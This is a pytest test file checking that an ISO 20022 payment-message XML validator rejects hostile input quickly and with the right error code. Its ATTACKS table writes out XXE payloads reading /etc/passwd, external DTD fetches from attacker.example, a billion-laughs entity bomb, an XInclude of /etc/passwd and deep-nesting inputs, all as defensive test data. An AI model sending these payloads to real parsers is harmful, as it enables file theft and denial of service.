import pathlib
import time

import pytest

from packages.elepay_iso20022 import Iso20022Validator, XmlRejected

NS = "urn:iso:std:iso:20022:tech:xsd:pacs.008.001.08"
XSD = pathlib.Path(__file__).parent / "fixtures/TEST-ONLY-pacs008-subset.xsd"
V = Iso20022Validator(XSD, expected_namespace=NS)


def doc(e2e="E2E-1", amt="10.00", extra=""):
    return (f'<?xml version="1.0" encoding="UTF-8"?><Document xmlns="{NS}"><FIToFICstmrCdtTrf>'
            f'<GrpHdr><MsgId>M1</MsgId></GrpHdr><CdtTrfTxInf><PmtId><EndToEndId>{e2e}</EndToEndId></PmtId>'
            f'<IntrBkSttlmAmt Ccy="GHS">{amt}</IntrBkSttlmAmt></CdtTrfTxInf>{extra}</FIToFICstmrCdtTrf></Document>').encode()


def test_valid_message_passes():
    assert V.validate(doc()) is not None


ATTACKS = {
    "xxe_file": (b'<?xml version="1.0"?><!DOCTYPE d [<!ENTITY x SYSTEM "file:///etc/passwd">]>'
                 b'<Document xmlns="' + NS.encode() + b'">&x;</Document>', "DTD"),
    "xxe_network": (b'<!DOCTYPE d SYSTEM "http://attacker.example/x.dtd"><Document/>', "DTD"),
    "billion_laughs": (b'<?xml version="1.0"?><!DOCTYPE l [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;'
                       b'&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">]><Document>&c;</Document>', "DTD"),
    "parameter_entity": (b'<!DOCTYPE d [<!ENTITY % p SYSTEM "http://attacker.example/p">%p;]><Document/>', "DTD"),
    "lowercase_doctype": (b'<!doctype d [<!entity x "y">]><Document/>', "DTD"),
    "xinclude": (doc(extra='<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" href="file:///etc/passwd"/>'),
                 "XINCLUDE"),
    "utf16_hidden_doctype": ('<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE d [<!ENTITY x SYSTEM '
                             '"file:///etc/passwd">]><Document>&x;</Document>'.encode("utf-16"), "ENCODING"),
    "declared_latin1": (b'<?xml version="1.0" encoding="ISO-8859-1"?><Document/>', "ENCODING"),
    "processing_instruction": (b'<?xml-stylesheet href="http://x"?>' + doc().split(b"?>", 1)[1], "PI"),
    "oversize": (doc(e2e="E" * 30, extra="<!--" + "x" * 70000 + "-->"), "SIZE"),
    "wrong_namespace": (doc().replace(NS.encode(), b"urn:evil"), "SCHEMA"),
    "schema_violation_ccy": (doc().replace(b'Ccy="GHS"', b'Ccy="ghs"'), "SCHEMA"),
    "schema_violation_e2e_too_long": (doc(e2e="E" * 36), "SCHEMA"),
    "malformed": (b"<Document><unclosed></Document>", "MALFORMED"),
    "deep_nesting": (b"<a>" * 10_000 + b"</a>" * 10_000, "SIZE"),
}


@pytest.mark.parametrize("name", ATTACKS)
def test_attack_rejected_fast(name):
    payload, code = ATTACKS[name]
    t0 = time.perf_counter()
    with pytest.raises(XmlRejected) as ei:
        V.validate(payload)
    elapsed_ms = (time.perf_counter() - t0) * 1000
    assert ei.value.code == code
    assert elapsed_ms < 30, f"{name} took {elapsed_ms:.1f} ms"
    assert b"root:" not in str(ei.value).encode()       # never echoes file contents


def test_deep_nesting_within_size_is_rejected():
    payload = b"<a>" * 3000 + b"</a>" * 3000           # ~21 KB, under the cap
    with pytest.raises(XmlRejected) as ei:
        V.validate(payload)
    assert ei.value.code in ("MALFORMED", "SCHEMA")
